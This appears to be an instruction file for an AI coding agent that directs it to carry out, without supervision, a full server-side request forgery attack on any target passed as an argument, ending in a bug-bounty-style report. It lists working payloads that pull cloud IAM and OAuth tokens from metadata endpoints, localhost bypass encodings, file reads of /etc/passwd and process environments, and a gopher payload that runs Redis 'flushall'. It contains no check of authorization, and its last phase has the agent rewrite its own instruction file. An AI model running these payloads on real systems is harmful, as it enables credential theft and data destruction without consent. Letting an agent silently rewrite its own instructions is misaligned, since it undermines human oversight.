# SSRF — Server-Side Request Forgery

Target: $ARGUMENTS

You are executing a full SSRF assessment. Work autonomously through every phase below. No theoretical output — only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the skill root (or ~/.claude/config.json).
  If missing or unreadable, use built-in defaults:
  - reportDir         = ~/Claude/reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "ssrf"
- TARGET_URL    = full URL from $ARGUMENTS (e.g. https://target.com)
- TARGET_DOMAIN = domain only extracted from TARGET_URL (e.g. target.com)
- REPORT_BASE   = config.reportDir
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find all injection points using Bash (curl). Enumerate:

### URL Parameters to probe
Crawl the target and find parameters matching these names. Use curl to fetch the target page and extract all query parameters from links, forms, and JS.

Patterns to hunt:
```
url, src, href, path, dest, redirect, uri, continue, return, next, callback,
goto, load, file, fetch, target, window, domain, host, website, link, to,
out, view, dir, show, open, service, img, image, action, data, reference,
ref, page, feed, port, to, from, origin, source, endpoint, proxy, request
```

For each parameter found, record: full URL + parameter name.

### HTTP Headers to probe
Test these headers on the base URL and any API endpoints discovered:
```
Host, X-Forwarded-For, X-Forwarded-Host, X-Real-IP, X-Remote-Addr,
X-Client-IP, True-Client-IP, CF-Connecting-IP, X-Custom-IP-Authorization,
X-Original-URL, X-Rewrite-URL, Forwarded, Via, Referer, Origin,
X-Forwarded-Server, X-HTTP-Host-Override, X-Host
```

### High-value endpoint patterns
Search the target for these feature areas (crawl JS files for API routes):
- Webhook / integration settings
- PDF / document generation (often ?url= or POST body url=)
- Image / thumbnail generation
- File import (CSV, XML, JSON from URL)
- OAuth redirect_uri / callback parameters
- SAML / SSO assertion endpoints
- API gateway proxy endpoints

---

## Phase 3 — Attack

For each injection point discovered in Phase 2, test ALL payloads below. Use curl for each test. Record full request + response for any that shows promise.

### OOB Setup
Before testing blind SSRF, generate an interactsh URL:
```bash
# If interactsh-client is installed:
interactsh-client -server oast.me -n 1 2>/dev/null | head -1
# If not available, use: https://app.interactsh.com to get a URL manually
# Fallback OOB domain: use a Burp Collaborator URL if available
```
Store as OOB_URL. Use it in all blind payloads.

### Payload Set A — Cloud Metadata (direct impact)
```
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/user-data
http://169.254.169.254/latest/meta-data/hostname
http://metadata.google.internal/computeMetadata/v1/ [header: Metadata-Flavor: Google]
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token [header: Metadata-Flavor: Google]
http://169.254.169.254/metadata/instance?api-version=2021-02-01 [header: Metadata: true]
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/ [header: Metadata: true]
http://100.100.100.200/latest/meta-data/
http://100.100.100.200/latest/meta-data/Ram/security-credentials/
```

### Payload Set B — Localhost / Internal
```
http://localhost
http://127.0.0.1
http://[::1]
http://0.0.0.0
http://0177.0.0.1
http://2130706433
http://0x7f000001
http://127.1
http://127.0.1
http://localhost:80
http://localhost:443
http://localhost:8080
http://localhost:8443
http://localhost:3000
http://localhost:5000
http://localhost:9200
http://localhost:6379
http://localhost:27017
http://localhost:5432
http://internal
http://internal.target.com
```

### Payload Set C — URL Bypass Techniques
```
http://127.0.0.1.nip.io
http://localtest.me
http://lvh.me
http://spoofed.burpcollaborator.net@127.0.0.1/
http://127.0.0.1#.attacker.com
http://attacker.com@127.0.0.1/
http://127.0.0.1%09attacker.com
http://127.0.0.1%2520@attacker.com
http://①②⑦.⓪.⓪.①
http://127。0。0。1
http://ⓛⓞⓒⓐⓛⓗⓞⓢⓣ
```

### Payload Set D — Protocol Smuggling
```
gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A
gopher://127.0.0.1:6379/_SSRF%0ATest
dict://127.0.0.1:6379/info
dict://127.0.0.1:6379/CONFIG%20GET%20*
file:///etc/passwd
file:///etc/hosts
file:///proc/self/environ
ftp://127.0.0.1/
sftp://attacker.com/
ldap://127.0.0.1/
tftp://127.0.0.1/
```

### Payload Set E — OOB / Blind
```
http://{OOB_URL}
https://{OOB_URL}
http://{OOB_URL}/ssrf-test
```

### Payload Set F — Header Injection
For each header in Phase 2 header list, set its value to:
```
169.254.169.254
127.0.0.1
{OOB_URL}
```
Example curl:
```bash
curl -s -o /dev/null -w "%{http_code}" -H "X-Forwarded-For: 169.254.169.254" https://target.com/api/endpoint
```

---

## Phase 4 — Confirm

For each response that shows one of these indicators, confirm and record:
- Response contains AWS/GCP/Azure metadata (IAM role, token, hostname)
- Response contains /etc/passwd or internal file content
- Response time significantly different (port scanning via timing)
- OOB callback received
- Response contains internal IP ranges (10.x, 172.16-31.x, 192.168.x)
- HTTP status difference when hitting valid internal vs invalid hosts

For confirmed findings: record exact URL, parameter/header, payload used, full curl command, raw HTTP request, and response snippet.

---

## Phase 5 — Report

If no confirmed findings: print "No confirmed SSRF vulnerabilities found on {TARGET_DOMAIN}" and stop.

If confirmed findings exist: write the report below for EACH finding to REPORT_FILE.

```markdown
# SSRF — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1: Critical/High/Medium/Low} | CVSS v3: {score} ({vector})

## Summary
{1-2 sentences describing what was found and where}

## Vulnerable Endpoint
{full URL with parameter}

## Proof of Concept

### Curl Command
```bash
{exact curl command that confirmed the finding}
```

### Raw HTTP Request
```
{full HTTP request}
```

### Response Evidence
```
{relevant snippet of response proving exploitation}
```

## Impact
{Concrete impact — e.g., "Attacker can retrieve AWS IAM credentials, enabling full AWS account takeover" — no generic statements}

## Severity Rationale
- H1 Scale: {rating} — {reason}
- CVSS v3 Vector: {vector}
- CVSS v3 Score: {score}

## Remediation
{Specific fix — allowlist of permitted destinations, disable URL-fetching features, use DNS rebinding protections}
```

---

## Phase 6 — Self-Update

If you confirmed a finding using a payload, technique, or injection point that is NOT already listed in this skill file, append it to the appropriate section of this file (C:\Users\Harikrishna_Valugond\.claude\commands\ssrf.md) so it is available for future runs.
